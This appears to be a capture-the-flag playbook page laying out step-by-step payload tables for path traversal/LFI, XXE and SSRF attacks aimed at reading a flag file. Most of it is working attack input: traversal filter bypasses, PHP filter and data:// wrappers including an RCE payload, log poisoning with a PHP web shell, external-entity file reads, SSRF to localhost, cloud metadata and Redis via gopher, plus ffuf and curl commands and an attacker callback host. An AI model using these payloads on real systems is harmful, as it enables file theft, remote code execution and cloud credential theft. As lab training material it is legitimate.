# Path: make the server read a file (path traversal / LFI, XXE, SSRF)

Three inputs, same goal (read `/flag/flag`): **A** a file/page **name**, **B** an **XML** body,
**C** a **URL**. CWE-22/23/73/98, 611, 918.

## A. File name input (`?file=`, `?page=`, `?doc=`, `/download/<name>`)
Note: [lfi-path-traversal](../05-injection/lfi-path-traversal.md)

### A1. Does the value reach the filesystem?
| Send | You see | Go |
|---|---|---|
| `file=<real name from the app>` | the document | baseline |
| `file=nope.txt` | error **showing a full path** (`/srv/docs/nope.txt`) | filesystem path + base folder known → A2 |
| `file=./<real>` and `file=x/../<real>` | same document | `..` resolved → A2 |
| `./<real>` → "not found" | name looked up in a list/DB | not LFI → [auth-escalate §IDOR](auth-escalate.md#4-objects-by-id-idor) / [sqli](sqli.md) on it |

### A2. Read the flag
| Send (in order) | You see | Go |
|---|---|---|
| `file=/flag/flag` | flag | done (mt9) |
| `file=../../../../flag/flag` | flag | done |
| `file=/etc/passwd` works but `/flag/flag` not | flag elsewhere | `/flag`, `/flag.txt`, `/proc/self/environ`, `/proc/self/cwd/app.py` (read the code: where is the flag?) |
| `../` stripped / blocked | filter | `....//`, `..%2f`, `%2e%2e%2f`, `..%252f`, keep the prefix: `docs/../../../flag/flag` |
| `.txt`/`.php` appended | forced suffix | read a file with that suffix, `%00` (old PHP), or `?file=../../flag/flag%23` |
| PHP site (`?page=about` → `about.php` included) | include | A3 |
```bash
ffuf -u "$T/view?file=FUZZ" -w wordlists/fuzz/lfi-jhaddix.txt -fs <baseline size>
```

### A3. PHP `include` → source → RCE
| Send | You see | Go |
|---|---|---|
| `?page=php://filter/convert.base64-encode/resource=index` | base64 → PHP source | read it (creds, flag path) |
| `?page=php://filter/convert.base64-encode/resource=/flag/flag` | base64 | decode → flag |
| `?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOz8+` | `uid=` | RCE (allow_url_include) |
| upload works anywhere + include | include your upload | [upload](upload.md) |
| logs readable (`/var/log/apache2/access.log`) | your User-Agent in it | log poisoning: UA `<?php system($_GET['c']); ?>` → `&c=cat /flag/flag` |

## B. XML input (XXE)
Note: [xxe](../05-injection/xxe.md). Find a field whose value is **shown back** (`<title>`, `<name>`).
| Send | You see | Go |
|---|---|---|
| `<!DOCTYPE x [<!ENTITY e "PROBE">]>` + `<title>&e;</title>` | `PROBE` shown | entities on → next row |
| `<!ENTITY e SYSTEM "file:///flag/flag">` | flag | done (inj4): `python scripts/injection/xxe_send.py $T/import --file /flag/flag`, or curl: `curl -s $T/import -H 'Content-Type: application/xml' --data-binary @xxe.xml` (or Burp Repeater) |
| "DOCTYPE not allowed" | DTDs off | try XInclude in one element (`<xi:include parse="text" href="file:///flag/flag"/>`, [xxe §2](../05-injection/xxe.md#2-variants)); nothing → other input |
| entity works but file has `<` `&` (breaks XML) | | `php://filter/convert.base64-encode/resource=…` (PHP) or CDATA via external DTD |
| nothing reflected | blind | external DTD on your server → OOB ([xxe §2](../05-injection/xxe.md#2-variants)) |
| no XML field but upload accepts SVG/DOCX/XLSX | XML in disguise | [xxe §3](../05-injection/xxe.md#3-xml-in-disguise) |
JSON API? Try sending it as `Content-Type: application/xml` with the same fields.

## C. URL input (SSRF)
Note: [ssrf](../05-injection/ssrf.md)
| Send | You see | Go |
|---|---|---|
| `url=http://YOU/` (+ `catch_server.py`) | request arrives | server-side fetch confirmed |
| `url=file:///flag/flag` | flag (maybe inside an `<img>` as base64 / bytes) | done (inj9) |
| `url=http://127.0.0.1:<port>/` for ports from the app (5000, 8080, 6379…) | internal page / different error per port | read internal admin pages, `/flag` on localhost |
| `127.0.0.1`/`localhost` blocked | filter | `127.1`, `0`, `[::1]`, `2130706433`, `localtest.me`, redirect from your server |
| `file://` blocked | | `FILE://`, `file:/flag/flag`, `gopher://`, `dict://` |
| cloud-ish | `http://169.254.169.254/latest/meta-data/` | creds |
| only "ok/failed" | blind | port scan by timing/error, `gopher://` to Redis → [redis](../09-network/redis.md) |

Got a file read but no flag? Read the app source and config → [next.md](next.md#file-read).
